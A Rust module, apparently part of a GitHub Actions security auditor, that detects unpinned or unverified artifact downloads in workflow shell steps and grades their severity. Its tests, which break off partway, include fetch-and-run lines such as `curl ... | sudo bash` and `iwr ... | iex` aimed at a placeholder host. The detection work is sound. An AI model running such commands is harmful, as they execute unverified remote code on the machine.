//! Cross-repo (external-artifact) taint audit.
//!
//! Detects `run:` blocks that pull third-party release artifacts via
//! `curl` / `wget` / `gh release download` / `pip install <url>` / language
//! package installers without SHA-pinning them. Emits a finding when the
//! download happens in a workflow whose permissions or triggers would let
//! the fetched artifact escalate into a supply-chain compromise.
//!
//! Zizmor does not audit this today because it focuses on `uses:` references;
//! cross-repo downloads happen inside `run:` shell commands.
//!
//! A download counts as verified only when its output file is known and the
//! next command that touches that file is a check that names it (`sha256sum
//! --check`, `gpg --verify`, `cosign verify-blob`) and whose failure stops the
//! script. Anything less certain is reported.

use std::net::{Ipv4Addr, Ipv6Addr};
use std::path::Path;

use super::shell::{self, Command, SUBSTITUTION};
use super::{AuditFinding, Check, Severity};

/// How deep to look for scripts quoted inside scripts (`sh -c "..."`).
const MAX_NESTING: usize = 5;

/// Commands that name tools as packages rather than run them.
const PACKAGE_MANAGERS: &[&str] = &[
    "apt", "apt-get", "apk", "yum", "dnf", "microdnf", "zypper", "pacman", "brew", "choco",
    "conda", "mamba", "port", "scoop", "snap", "winget",
];

/// Words that may precede the command that actually runs.
const COMMAND_PREFIXES: &[&str] = &[
    "if", "then", "else", "elif", "while", "until", "do", "!", "{", "time", "sudo", "doas", "env",
    "command", "builtin", "exec", "nohup", "nice", "ionice", "stdbuf", "setsid", "timeout",
    "xargs", "retry",
];

const SHELLS: &[&str] = &[
    "sh",
    "bash",
    "zsh",
    "dash",
    "ksh",
    "ash",
    "fish",
    "pwsh",
    "powershell",
    "eval",
    "source",
    ".",
    "iex",
    "invoke-expression",
];

/// Commands that only pass on text that is already on the runner.
const LOCAL_TEXT_COMMANDS: &[&str] = &[
    "", "}", "fi", "done", "esac", "for", "case", "select", "read", "true", ":", "[", "[[", "test",
    "awk", "cat", "cut", "echo", "envsubst", "grep", "head", "jq", "printf", "sed", "sort", "tail",
    "tee", "tr", "uniq", "wc", "yes", "yq",
];

/// Commands that do not run a file given to them, or hide a change to it.
const HARMLESS_COMMANDS: &[&str] = &[
    "chmod", "du", "echo", "file", "ls", "mkdir", "printf", "rm", "stat", "test", "[", "[[",
];

/// `curl` options that take a value, except the ones [`curl`] interprets.
const CURL_VALUE_OPTIONS: &[&str] = &[
    "--abstract-unix-socket",
    "--aws-sigv4",
    "--cacert",
    "--capath",
    "--cert",
    "--cert-type",
    "--ciphers",
    "--connect-timeout",
    "--connect-to",
    "--continue-at",
    "--cookie",
    "--cookie-jar",
    "--crlfile",
    "--dump-header",
    "--ftp-port",
    "--header",
    "--hostpubsha256",
    "--interface",
    "--key",
    "--key-type",
    "--limit-rate",
    "--max-filesize",
    "--max-redirs",
    "--max-time",
    "--netrc-file",
    "--noproxy",
    "--oauth2-bearer",
    "--output-dir",
    "--pass",
    "--pinnedpubkey",
    "--proto",
    "--proto-default",
    "--proto-redir",
    "--proxy",
    "--proxy-header",
    "--proxy-user",
    "--quote",
    "--range",
    "--rate",
    "--referer",
    "--resolve",
    "--retry",
    "--retry-delay",
    "--retry-max-time",
    "--speed-limit",
    "--speed-time",
    "--stderr",
    "--time-cond",
    "--tls-max",
    "--trace",
    "--trace-ascii",
    "--unix-socket",
    "--user",
    "--user-agent",
    "--write-out",
];

const WGET_VALUE_OPTIONS: &[&str] = &[
    "--body-data",
    "--body-file",
    "--ca-certificate",
    "--certificate",
    "--connect-timeout",
    "--cut-dirs",
    "--directory-prefix",
    "--execute",
    "--header",
    "--level",
    "--limit-rate",
    "--method",
    "--output-file",
    "--password",
    "--post-data",
    "--post-file",
    "--private-key",
    "--quota",
    "--read-timeout",
    "--referer",
    "--timeout",
    "--tries",
    "--user",
    "--user-agent",
    "--wait",
    "--waitretry",
];

const POWERSHELL_VALUE_OPTIONS: &[&str] = &[
    "-authentication",
    "-contenttype",
    "-credential",
    "-headers",
    "-maximumredirection",
    "-maximumretrycount",
    "-proxy",
    "-retryintervalsec",
    "-sessionvariable",
    "-timeoutsec",
    "-token",
    "-useragent",
    "-websession",
];

pub(super) fn check_run_block(
    file: &Path,
    run: &str,
    pr_triggered: bool,
    privileged: bool,
    findings: &mut Vec<AuditFinding>,
    is_warning: bool,
) {
    let Some(label) = unpinned_download(run, 0) else {
        return;
    };

    // An external download with no SHA in a workflow that writes / uses
    // secrets / is PR-triggered is the full attack story.
    let severity = if privileged && pr_triggered {
        Severity::Critical
    } else if privileged || pr_triggered {
        Severity::High
    } else {
        Severity::Medium
    };

    findings.push(AuditFinding {
        check: Check::ExternalArtifacts,
        target: None,
        file: file.to_path_buf(),
        severity,
        title: format!("Unpinned external artifact download (`{label}`)"),
        detail: format!(
            "A `run:` block invokes `{label}` to pull a remote artifact without \
             pinning to an immutable SHA or digest. A compromised or tampered \
             upstream turns into code execution inside this workflow. Pin \
             downloads to a specific release SHA, verify the checksum of the \
             downloaded file by name before using it, \
             or replace with a SHA-pinned `uses:` action. Context: privileged={privileged}, \
             pr_triggered={pr_triggered}."
        ),
        is_warning,
    });
}

/// Label of the first download in `script` that is neither pinned nor verified.
fn unpinned_download(script: &str, nesting: usize) -> Option<&'static str> {
    if nesting > MAX_NESTING {
        return Some("deeply nested shell command");
    }
    let commands = shell::parse(script);
    commands.iter().enumerate().find_map(|(index, command)| {
        check_command(&commands, index).or_else(|| {
            // Quoted arguments and here-documents can be scripts themselves.
            command
                .words
                .iter()
                .chain([&command.input])
                // `${X// /}` stays the same word however often it is read.
                .filter(|text| text.trim().contains(char::is_whitespace) && *text != script)
                .find_map(|text| unpinned_download(text, nesting + 1))
        })
    })
}

fn check_command(commands: &[Command], index: usize) -> Option<&'static str> {
    let Some(fetch) = fetch(&commands[index].words) else {
        // Something unknown writes a script for a shell to run.
        let unknown = !LOCAL_TEXT_COMMANDS.contains(&tool(&commands[index].words).as_str());
        let feeds_shell = commands[index]
            .piped_to
            .is_some_and(|next| SHELLS.contains(&tool(&commands[next].words).as_str()));
        return (unknown && feeds_shell).then_some("pipe to shell");
    };
    let output = Output::follow(commands, index, fetch.outputs);
    let harmless = !output.executed
        && (fetch.no_download && output.files.is_empty() && !output.transformed
            || output.is_verified(commands));
    (!fetch.pinned && !harmless).then_some(fetch.label)
}

// ─── Command names and files ─────────────────────────────────────────────────

/// Lowercased program name of a word: no directory, no `.exe`.
fn program(word: &str) -> String {
    let lower = file_name(word).to_ascii_lowercase();
    lower.strip_suffix(".exe").unwrap_or(&lower).to_string()
}

fn file_name(path: &str) -> &str {
    path.rsplit(['/', '\\']).next().unwrap_or(path)
}

fn is_assignment(word: &str) -> bool {
    word.split_once('=').is_some_and(|(name, _)| {
        !name.is_empty() && name.bytes().all(|b| b.is_ascii_alphanumeric() || b == b'_')
    })
}

/// Index of the word that names the program, after keywords, assignments and
/// wrappers such as `sudo -E` or `timeout 30`.
fn program_index(words: &[String]) -> usize {
    let mut wrapped = false;
    words
        .iter()
        .position(|word| {
            if COMMAND_PREFIXES.contains(&word.as_str()) {
                wrapped = true;
                return false;
            }
            let wrapper_argument = wrapped
                && (word.starts_with('-') || word.starts_with(|c: char| c.is_ascii_digit()));
            !is_assignment(word) && !wrapper_argument
        })
        .unwrap_or(words.len())
}

/// Program a command runs, or an empty string when it only sets variables.
fn tool(words: &[String]) -> String {
    words
        .get(program_index(words))
        .map_or_else(String::new, |word| program(word))
}

/// True when `text` contains `name` as a complete file name.
fn mentions(text: &str, name: &str) -> bool {
    let is_part = |c: char| c.is_ascii_alphanumeric() || matches!(c, '_' | '-');
    text.match_indices(name).any(|(start, _)| {
        let after = &text[start + name.len()..];
        let continues = after.starts_with(is_part)
            || after
                .strip_prefix('.')
                .is_some_and(|rest| rest.starts_with(is_part));
        !continues && !text[..start].ends_with(|c| is_part(c) || c == '.')
    })
}

// ─── Where a download goes ───────────────────────────────────────────────────

struct Output {
    files: Vec<String>,
    /// Runs as code: piped into a shell, or `bash -c "$(curl ...)"`.
    executed: bool,
    /// Piped through something other than a text filter.
    transformed: bool,
    /// First command after the download and everything it is piped into.
    next: usize,
}

impl Output {
    fn follow(commands: &[Command], download: usize, files: Vec<String>) -> Self {
        let mut output = Self {
            files,
            executed: false,
            transformed: false,
            next: download + 1,
        };
        let mut at = download;
        // The links never form a cycle; the bound only makes that obvious.
        for _ in 0..commands.len() {
            let command = &commands[at];
            output.next = output.next.max(at + 1);
            output.files.extend(
                command
                    .writes
                    .iter()
                    .filter(|file| !is_discard(file))
                    .cloned(),
            );
            let captured = command.piped_to.is_none();
            let Some(next) = command.piped_to.or(command.captured_by) else {
                break;
            };
            let reader = &commands[next];
            let name = tool(&reader.words);
            output.executed |= SHELLS.contains(&name.as_str())
                || (captured && name.contains(SUBSTITUTION))
                || runs_standard_input(&name, &reader.words);
            if !captured {
                if name == "tee" {
                    let operands = reader.words.iter().skip(program_index(&reader.words) + 1);
                    output
                        .files
                        .extend(operands.filter(|word| !word.starts_with('-')).cloned());
                }
                output.transformed |= !LOCAL_TEXT_COMMANDS.contains(&name.as_str());
            }
            at = next;
        }
        output
    }

    /// Every file is known, and is checked by name before anything else uses it.
    fn is_verified(&self, commands: &[Command]) -> bool {
        !self.files.is_empty()
            && self.files.iter().all(|file| {
                let name = file_name(file);
                !name.is_empty()
                    && !name.contains(SUBSTITUTION)
                    && !name.contains(['*', '?', '{'])
                    && (self.next..commands.len())
                        .find_map(|index| verifies(commands, index, name))
                        .unwrap_or(false)
            })
    }
}

fn is_discard(file: &str) -> bool {
    matches!(
        file.to_ascii_lowercase().as_str(),
        "/dev/null" | "nul" | "$null"
    )
}

/// True for `curl ... | python3` and the like, but not `| python3 script.py`.
fn runs_standard_input(name: &str, words: &[String]) -> bool {
    let interpreter = ["python", "perl", "ruby", "node", "php"]
        .iter()
        .any(|known| name.starts_with(known));
    interpreter
        && !words
            .iter()
            .skip(program_index(words) + 1)
            .any(|word| word != "-")
}

/// Whether command `index` verifies the file `name`: `None` when it does not
/// use the file, `Some(false)` when it uses it without checking it.
fn verifies(commands: &[Command], index: usize, name: &str) -> Option<bool> {
    let command = &commands[index];
    let words = &command.words;
    let tool = tool(words);

    if is_checksum_check(command) {
        let by_name = mentions(&command.input, name)
            || words.iter().any(|word| {
                // `x.sha256` lists the checksum of `x`.
                file_name(word)
                    .strip_prefix(name)
                    .and_then(|rest| rest.strip_prefix(['.', '-', '_']))
                    .is_some_and(|rest| rest.contains("sha") || rest.contains("sum"))
            });
        if by_name {
            return Some(protects(commands, index, index, name));
        }
    }
    if command.writes.iter().any(|file| mentions(file, name)) {
        return Some(false);
    }
    let argument = words.iter().position(|word| mentions(word, name));
    if argument.is_none() && !mentions(&command.input, name) {
        return None;
    }
    let is_signature_check = match tool.as_str() {
        "gpg" | "gpg2" => words.iter().any(|word| word == "--verify"),
        "gpgv" => true,
        "cosign" => words.iter().any(|word| word.starts_with("verify")),
        _ => false,
    };
    if is_signature_check {
        return Some(protects(commands, index, index, name));
    }
    let reader = std::iter::successors(command.piped_to, |&next| commands[next].piped_to)
        .take(commands.len())
        .find(|&next| is_checksum_check(&commands[next]));
    if let Some(reader) = reader {
        // For `grep NAME LIST | sha256sum -c` the name must be the pattern;
        // as the list, the file would be vouching for itself.
        let names_file = match tool.as_str() {
            "echo" | "printf" => true,
            "grep" | "egrep" | "fgrep" => {
                let start = program_index(words) + 1;
                words
                    .iter()
                    .skip(start)
                    .position(|word| !word.starts_with('-'))
                    .map(|offset| offset + start)
                    == argument
            }
            _ => false,
        };
        return Some(names_file && protects(commands, index, reader, name));
    }
    (!HARMLESS_COMMANDS.contains(&tool.as_str())).then_some(false)
}

/// `sha256sum --check` and friends.
fn is_checksum_check(command: &Command) -> bool {
    matches!(
        tool(&command.words).as_str(),
        "sha256sum" | "sha384sum" | "sha512sum" | "shasum" | "b2sum"
    ) && command.words.iter().any(|word| {
        word == "--check"
            || word
                .strip_prefix('-')
                .is_some_and(|flags| !flags.starts_with('-') && flags.contains('c'))
    })
}

/// Whether a failed `check`, in the pipeline that includes command `index`,
/// keeps the rest of the script from using the file `name`.
fn protects(commands: &[Command], index: usize, check: usize, name: &str) -> bool {
    let errors_are_ignored = |command: &Command| {
        tool(&command.words) == "set" && command.words.iter().any(|word| word.starts_with("+e"))
    };
    if commands[check].piped_to.is_some()
        || commands[check].captured_by.is_some()
        || commands[..check].iter().any(errors_are_ignored)
    {
        return false;
    }
    let statement = commands[check].statement;
    let aborts = |command: &Command| {
        let mut words = command.words.iter().skip(program_index(&command.words));
        match words.next().map(String::as_str) {
            Some("exit" | "return") => words.next().is_some_and(|code| code != "0"),
            Some("false") => true,
            _ => false,
        }
    };

    let mut first = index;
    while first > 0 && commands[first - 1].piped_to == Some(first) {
        first -= 1;
    }
    if let Some("if" | "elif" | "while" | "until" | "!") =
        commands[first].words.first().map(String::as_str)
    {
        // Only a condition, so the body has to stop the script.
        return commands[check..]
            .iter()
            .take_while(|command| command.words.first().is_none_or(|word| word != "fi"))
            .any(aborts);
    }
    if let Some(fallback) = commands[check].fallback {
        return commands[fallback..]
            .iter()
            .take_while(|command| command.statement == statement)
            .any(aborts);
    }
    // `check && use` protects what is chained to it, and nothing after that.
    !commands[check].failure_is_ignored
        || !commands[check + 1..].iter().any(|command| {
            command.statement != statement
                && !HARMLESS_COMMANDS.contains(&tool(&command.words).as_str())
                && command.words.iter().any(|word| mentions(word, name))
        })
}

// ─── Recognising downloads ───────────────────────────────────────────────────

struct Fetch {
    label: &'static str,
    /// Files it is known to write. `$()` stands for "a file, name unknown".
    outputs: Vec<String>,
    pinned: bool,
    /// Sends data or throws the response away instead of fetching a file.
    no_download: bool,
    /// Has an argument that can only be a remote location, so it is a download
    /// even when the program name is not the first word.
    explicit: bool,
}

/// The download a command performs, if any.
fn fetch(words: &[String]) -> Option<Fetch> {
    let start = program_index(words);
    if PACKAGE_MANAGERS.contains(&program(words.get(start)?).as_str()) {
        return None;
    }
    let xargs = words.iter().position(|word| word == "xargs");
    // A wrapper this audit does not know (`retry_with_backoff curl ...`) must
    // not hide the download, so look at every word.
    (start..words.len()).find_map(|index| {
        let mut args = &words[index + 1..];
        let from_input;
        if xargs.is_some_and(|xargs| xargs < index) {
            // `xargs` adds arguments this audit cannot see.
            from_input = [args, &["$args".to_string()]].concat();
            args = &from_input;
        }
        let found = match program(&words[index]).as_str() {
            "curl" => curl(args),
            "wget" | "wget2" => wget(args, "wget"),
            "aria2c" => wget(args, "aria2c"),
            "invoke-webrequest" | "iwr" => powershell(args, "Invoke-WebRequest"),
            "invoke-restmethod" | "irm" => powershell(args, "Invoke-RestMethod"),
            "gh" => gh(args),
            "npm" | "pnpm" | "yarn" | "bun" => npm(args),
            "go" => go(args),
            "cargo" => cargo(args),
            name if name == "pip" || name.starts_with("pip3") || name == "pipx" => pip(args),
            name if name.starts_with("python") && args.first().is_some_and(|arg| arg == "-m") => {
                args.get(1)
                    .filter(|module| *module == "pip")
                    .and_then(|_| pip(&args[2..]))
            }
            _ => None,
        }?;
        (index == start || found.explicit).then_some(found)
    })
}

/// Build a [`Fetch`] from the locations a downloader was given.
fn from_urls(
    label: &'static str,
    urls: &[&str],
    outputs: Vec<String>,
    no_download: bool,
) -> Option<Fetch> {
    let remote: Vec<&str> = urls.iter().copied().filter(|url| !is_local(url)).collect();
    (!remote.is_empty()).then(|| Fetch {
        label,
        outputs,
        pinned: remote.iter().all(|url| is_sha_pinned(url)),
        no_download,
        explicit: remote.iter().any(|url| {
            let host = url.split('/').next().unwrap_or(url);
            url.contains("://")
                || url.contains('$')
                || (host.len() < url.len() && !host.starts_with('.') && host.contains('.'))
        }),
    })
}

/// Name a downloader derives from the URL.
fn remote_name(url: &str) -> String {
    let path = url.split(['?', '#']).next().unwrap_or(url);
    let path = path.split_once("://").map_or(path, |(_, rest)| rest);
    path.split_once('/')
        .map(|(_, path)| file_name(path))
        .filter(|name| !name.is_empty())
        .unwrap_or(SUBSTITUTION)
        .to_string()
}

fn curl(args: &[String]) -> Option<Fetch> {
    let mut urls = Vec::new();
    let mut outputs = Vec::new();
    let (mut remote_names, mut sends, mut get, mut discards) = (false, false, false, false);
    let mut args = args.iter().map(String::as_str);
    while let Some(arg) = args.next() {
        let Some(short) = arg.strip_prefix('-').filter(|rest| !rest.is_empty()) else {
            urls.push(arg);
            continue;
        };
        if short.starts_with('-') {
            match arg {
                "--output" => outputs.extend(args.next()),
                "--url" => urls.extend(args.next()),
                "--config" => urls.push("$config"),
                "--request" => sends |= args.next().is_some_and(is_sending_method),
                "--data" | "--data-ascii" | "--data-binary" | "--data-raw" | "--data-urlencode"
                | "--form" | "--form-string" | "--json" | "--upload-file" => {
                    args.next();
                    sends = true;
                }
                "--get" => get = true,
                "--head" => discards = true,
                "--remote-name" | "--remote-name-all" => remote_names = true,
                "--help" | "--manual" | "--version" => return None,
                _ if CURL_VALUE_OPTIONS.contains(&arg) => {
                    args.next();
                }
                _ => {}
            }
            continue;
        }
        for (position, flag) in short.char_indices() {
            if "AbcCDeEHmPQrtuUwxyYz".contains(flag) || "dFKoTX".contains(flag) {
                let inline = &short[position + flag.len_utf8()..];
                let value = if inline.is_empty() {
                    args.next()
                } else {
                    Some(inline)
                };
                match flag {
                    'd' | 'F' | 'T' => sends = true,
                    'K' => urls.push("$config"),
                    'o' => outputs.extend(value),
                    'X' => sends |= value.is_some_and(is_sending_method),
                    _ => {}
                }
                break;
            }
            match flag {
                'G' => get = true,
                'I' => discards = true,
                'O' => remote_names = true,
                'h' | 'M' | 'V' => return None,
                _ => {}
            }
        }
    }
    let (thrown_away, mut outputs): (Vec<&str>, Vec<&str>) =
        outputs.into_iter().partition(|file| is_discard(file));
    outputs.retain(|file| *file != "-");
    let mut outputs: Vec<String> = outputs.into_iter().map(str::to_string).collect();
    if remote_names {
        outputs.extend(urls.iter().map(|url| remote_name(url)));
    }
    let no_download = (sends && !get) || discards || !thrown_away.is_empty();
    from_urls("curl", &urls, outputs, no_download)
}

fn is_sending_method(method: &str) -> bool {
    ["POST", "PUT", "PATCH", "DELETE", "HEAD"]
        .iter()
        .any(|known| known.eq_ignore_ascii_case(method))
}

/// `wget`, `wget2` and `aria2c`, which save to a file unless told otherwise.
fn wget(args: &[String], label: &'static str) -> Option<Fetch> {
    let output_flag = if label == "aria2c" { 'o' } else { 'O' };
    let value_flags = if label == "aria2c" {
        "dijkorsxl"
    } else {
        "aABDeilnoOPQRtTUwX"
    };
    let mut urls = Vec::new();
    let mut output = None;
    let mut spider = false;
    let mut args = args.iter().map(String::as_str);
    while let Some(arg) = args.next() {
        let Some(short) = arg.strip_prefix('-').filter(|rest| !rest.is_empty()) else {
            urls.push(arg);
            continue;
        };
        if short.starts_with('-') {
            let (name, value) = arg
                .split_once('=')
                .map_or((arg, None), |(name, value)| (name, Some(value)));
            match name {
                "--output-document" | "--out" => output = value.or_else(|| args.next()),
                "--input-file" => urls.push("$input"),
                "--spider" => spider = true,
                "--help" | "--version" => return None,
                _ if value.is_none() && WGET_VALUE_OPTIONS.contains(&name) => {
                    args.next();
                }
                _ => {}
            }
            continue;
        }
        for (position, flag) in short.char_indices() {
            if flag == 'n' && label != "aria2c" {
                // `-nv`, `-nc`, ...: the next letter belongs to it.
                break;
            }
            if value_flags.contains(flag) {
                let inline = &short[position + 1..];
                let value = if inline.is_empty() {
                    args.next()
                } else {
                    Some(inline)
                };
                if flag == output_flag {
                    output = value;
                } else if flag == 'i' {
                    urls.push("$input");
                }
                break;
            }
        }
    }
    let (outputs, discards) = match output {
        Some("-") => (Vec::new(), false),
        Some(file) if is_discard(file) => (Vec::new(), true),
        Some(file) => (vec![file.to_string()], false),
        None => (urls.iter().map(|url| remote_name(url)).collect(), false),
    };
    let outputs = if spider { Vec::new() } else { outputs };
    from_urls(label, &urls, outputs, spider || discards)
}

fn powershell(args: &[String], label: &'static str) -> Option<Fetch> {
    let mut urls = Vec::new();
    let mut outputs = Vec::new();
    let mut sends = false;
    let mut args = args.iter().map(String::as_str);
    while let Some(arg) = args.next() {
        match arg.to_ascii_lowercase().as_str() {
            "-uri" => urls.extend(args.next()),
            "-outfile" => outputs.extend(args.next().map(str::to_string)),
            "-method" => sends |= args.next().is_some_and(is_sending_method),
            "-body" | "-infile" | "-form" => {
                args.next();
                sends = true;
            }
            option if POWERSHELL_VALUE_OPTIONS.contains(&option) => {
                args.next();
            }
            option if option.starts_with('-') => {}
            _ => urls.push(arg),
        }
    }
    from_urls(label, &urls, outputs, sends)
}

fn gh(args: &[String]) -> Option<Fetch> {
    let mut plain = Vec::new();
    let mut output = None;
    let mut args = args.iter().map(String::as_str);
    while let Some(arg) = args.next() {
        match arg {
            "-R" | "--repo" | "-D" | "--dir" | "-A" | "--archive" => {
                args.next();
            }
            "-O" | "--output" | "-p" | "--pattern" => output = args.next().or(output),
            _ if arg.starts_with('-') => {}
            _ => plain.push(arg),
        }
    }
    plain.starts_with(&["release", "download"]).then(|| Fetch {
        label: "gh release download",
        outputs: vec![
            output
                .filter(|file| *file != "-")
                .unwrap_or(SUBSTITUTION)
                .to_string(),
        ],
        pinned: false,
        no_download: false,
        explicit: true,
    })
}

/// The first argument that is not an option.
fn subcommand(args: &[String]) -> &str {
    args.iter()
        .find(|arg| !arg.starts_with('-') && !arg.starts_with('+'))
        .map_or("", String::as_str)
}

/// Arguments that name something by URL, without the values of `index_options`,
/// which say where a package index is.
fn url_arguments<'a>(args: &'a [String], index_options: &[&str]) -> Vec<&'a str> {
    let mut urls = Vec::new();
    let mut args = args.iter().map(String::as_str);
    while let Some(arg) = args.next() {
        if index_options.contains(&arg) {
            args.next();
        } else if !index_options.iter().any(|option| {
            arg.strip_prefix(option)
                .is_some_and(|rest| rest.starts_with('='))
        }) {
            // `name @ https://...` is one argument.
            urls.extend(arg.split_whitespace().filter(|part| part.contains("://")));
        }
    }
    urls
}

fn pip(args: &[String]) -> Option<Fetch> {
    if !matches!(subcommand(args), "install" | "download" | "wheel") {
        return None;
    }
    let urls = url_arguments(
        args,
        &[
            "-i",
            "--index-url",
            "--extra-index-url",
            "-f",
            "--find-links",
            "--proxy",
            "--trusted-host",
        ],
    );
    let label = if urls.iter().any(|url| url.starts_with("git+")) {
        "pip install git+URL"
    } else {
        "pip install URL"
    };
    from_urls(label, &urls, Vec::new(), false)
}

fn npm(args: &[String]) -> Option<Fetch> {
    if !matches!(subcommand(args), "install" | "i" | "add") {
        return None;
    }
    let urls = url_arguments(args, &["--registry"]);
    if let Some(fetch) = from_urls("npm install URL", &urls, Vec::new(), false) {
        return Some(fetch);
    }
    let registry = args.iter().enumerate().find_map(|(index, arg)| {
        let rest = arg.strip_prefix("--registry")?;
        rest.strip_prefix('=')
            .or_else(|| args.get(index + 1).map(String::as_str))
    })?;
    from_urls("npm install --registry", &[registry], Vec::new(), false)
}

fn go(args: &[String]) -> Option<Fetch> {
    if !matches!(subcommand(args), "install" | "get") {
        return None;
    }
    // `./cmd/tool` and names without a dot in the first element are local.
    let remote: Vec<&str> = args
        .iter()
        .map(String::as_str)
        .filter(|arg| !arg.starts_with(['-', '.', '/']))
        .filter(|arg| {
            arg.contains('$') || arg.split('/').next().is_some_and(|host| host.contains('.'))
        })
        .collect();
    let label = if subcommand(args) == "get" {
        "go get"
    } else {
        "go install"
    };
    (!remote.is_empty()).then(|| Fetch {
        label,
        outputs: Vec::new(),
        pinned: remote.iter().all(|module| {
            module
                .rsplit_once('@')
                .is_some_and(|(_, version)| is_full_sha(version))
        }),
        no_download: false,
        explicit: true,
    })
}

fn cargo(args: &[String]) -> Option<Fetch> {
    let value = |name: &str| {
        args.iter().enumerate().find_map(|(index, arg)| {
            let rest = arg.strip_prefix(name)?;
            rest.strip_prefix('=').or_else(|| {
                rest.is_empty()
                    .then(|| args.get(index + 1).map(String::as_str))?
            })
        })
    };
    let source = (subcommand(args) == "install").then(|| value("--git"))??;
    let mut fetch = from_urls("cargo install --git", &[source], Vec::new(), false)?;
    fetch.pinned |= value("--rev").is_some_and(is_full_sha);
    fetch.explicit = true;
    Some(fetch)
}

// ─── URLs ────────────────────────────────────────────────────────────────────

/// True for a URL that stays on the runner.
fn is_local(url: &str) -> bool {
    let (scheme, rest) = url.split_once("://").unwrap_or(("http", url));
    if scheme.eq_ignore_ascii_case("file") {
        return true;
    }
    if rest.contains('\\') {
        return false;
    }
    let authority = rest.split(['/', '?', '#']).next().unwrap_or(rest);
    let host = authority.rsplit('@').next().unwrap_or(authority);
    if let Some(bracketed) = host.strip_prefix('[') {
        return bracketed
            .split(']')
            .next()
            .and_then(|address| address.parse::<Ipv6Addr>().ok())
            .is_some_and(|address| address.is_loopback());
    }
    let host = host.split(':').next().unwrap_or(host).to_ascii_lowercase();
    host == "localhost"
        || host.ends_with(".localhost")
        || host
            .parse::<Ipv4Addr>()
            .is_ok_and(|address| address.is_loopback() || address.is_unspecified())
}

/// True when a GitHub URL selects its content by full commit SHA, which is as
/// immutable as `uses: owner/repo@<sha>`.
fn is_sha_pinned(url: &str) -> bool {
    let lower = url.to_ascii_lowercase();
    let url = lower.strip_prefix("git+").unwrap_or(&lower);
    let url = url.split('#').next().unwrap_or(url);
    let Some(path) = [
        "https://github.com/",
        "http://github.com/",
        "https://raw.githubusercontent.com/",
        "http://raw.githubusercontent.com/",
        "https://codeload.github.com/",
        "https://api.github.com/",
    ]
    .iter()
    .find_map(|prefix| url.strip_prefix(prefix)) else {
        return false;
    };
    // A release asset or a branch can have a SHA for a name.
    if path.contains("/releases/") || path.contains("/refs/") {
        return false;
    }
    path.split(['/', '@', '=', '&', '?']).skip(2).any(|part| {
        let name = part
            .strip_suffix(".tar.gz")
            .or_else(|| part.strip_suffix(".zip"))
            .unwrap_or(part);
        is_full_sha(name)
    })
}

fn is_full_sha(text: &str) -> bool {
    text.len() == 40 && text.bytes().all(|b| b.is_ascii_hexdigit())
}

// ─── Tests ──────────────────────────────────────────────────────────────────

#[cfg(test)]
#[allow(clippy::unwrap_used)]
mod tests {
    use super::*;
    use std::path::PathBuf;
    use yaml_rust2::{Yaml, YamlLoader};

    fn parse(src: &str) -> (PathBuf, Yaml) {
        (
            PathBuf::from("workflow.yml"),
            YamlLoader::load_from_str(src).unwrap().remove(0),
        )
    }

    fn run_check(doc: &(PathBuf, Yaml)) -> Vec<AuditFinding> {
        run_check_at(doc, crate::policy::CheckLevel::Deny)
    }

    fn run_check_at(doc: &(PathBuf, Yaml), level: crate::policy::CheckLevel) -> Vec<AuditFinding> {
        let checks = crate::policy::CheckConfig {
            external_artifacts: level,
            ..crate::policy::CheckConfig::default()
        };
        let trust = crate::audit::TrustLists::builtin();
        let docs = std::slice::from_ref(doc);
        let mut findings = crate::audit::run(docs, &[], &[], &checks, &trust);
        findings.retain(|finding| finding.check == Check::ExternalArtifacts);
        findings
    }

    #[test]
    fn unverified_downloads_are_reported() {
        const SHA: &str = "0123456789012345678901234567890123456789";
        let scripts = [
            // Runs the moment it arrives; an unrelated check does not help.
            "curl -fsSL https://x.example/x.sh | sudo bash\necho \"$SUM  other\" | sha256sum -c",
            "curl -fsSL https://x.example/x.sh |bash\necho \"$SUM  x.sh\" | sha256sum -c",
            "bash -c \"$(curl -fsSL https://x.example/x.sh)\"",
            "source <(curl -fsSL https://x.example/x.sh)",
            "eval `wget -qO- https://x.example/x.sh`",
            "(curl https://x.example/x; echo) | sh",
            // Not a check of the downloaded file.
            "curl https://x.example/x -o x\n# TODO: sha256sum --check\n./x",
            "curl https://x.example/x -o x\nsha256sum x | cut -c1-64\n./x",
            "curl https://x.example/x -o x\ncurl https://y.example/y -o y\necho \"$SUM  y\" | sha256sum -c\n./x",
            "curl https://x.example/x -o x\necho \"$SUM  x-old\" | sha256sum -c\n./x",
            "curl https://x.example/x -o x\nsha256sum -c sums.txt\n./x",
            // The list of checksums came from the same place.
            "curl -O https://x.example/x\ncurl -O https://x.example/x.sha256\nsha256sum -c x.sha256",
            "curl -O https://x.example/x\ncurl -O https://x.example/sums\ngrep x sums | sha256sum -c",
            // Used first, or the failure is ignored.
            "curl https://x.example/x -o x\n./x\necho \"$SUM  x\" | sha256sum -c",
            "curl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c || true\n./x",
            "curl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c || exit 0\n./x",
            "curl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c && echo ok\n./x",
            "curl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c | tee log\n./x",
            "curl https://x.example/x -o x\nif ! echo \"$SUM  x\" | sha256sum -c; then echo bad; fi\n./x",
            "curl https://x.example/x -o x\n! echo \"$SUM  x\" | sha256sum -c\n./x",
            "set +e\ncurl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c\n./x",
            "curl https://x.example/x -o x\necho \"$SUM  x\" | sha256sum -c &\n./x",
            // Hidden from a plain text search, or behind an unknown wrapper.
            "c'u'rl \\\n  https://x.example/x -o x",
            "retry_twice curl https://x.example/x -o x",
            "echo https://x.example/x | xargs curl -O",
            "if ! curl x.example/x -o x; then exit 1; fi",
            "echo it's\ncurl https://x.example/x -o x",
            "cat > get.sh <<'EOF'\ncurl https://x.example/x -o x\nEOF",
            "ssh host \"curl https://x.example/x -o x\"",
            "curl \"$URL\" -o x",
            "curl http://localhost@x.example/x -o x",
            "curl http://localhost.x.example/x -o x",
            "curl -X POST https://x.example/x -d a=b -o x",
            "curl -X POST https://x.example/x | sh",
            "iwr https://x.example/x.ps1 | iex",
            "Invoke-WebRequest -Uri $url -OutFile x.exe",
            "wget https://x.example/x",
            "aria2c https://x.example/x",
            "some-fetcher https://x.example/x | sh",
            "gh release download v1 -R o/r -p 'x_*'",
            // Installers.
            "pip install \"git+https://github.com/o/r\"",
            "pip install -U git+https://github.com/o/r",
            "python3 -m pip install 'r @ https://x.example/r.whl'",
            "npm install -g https://x.example/x.tgz",
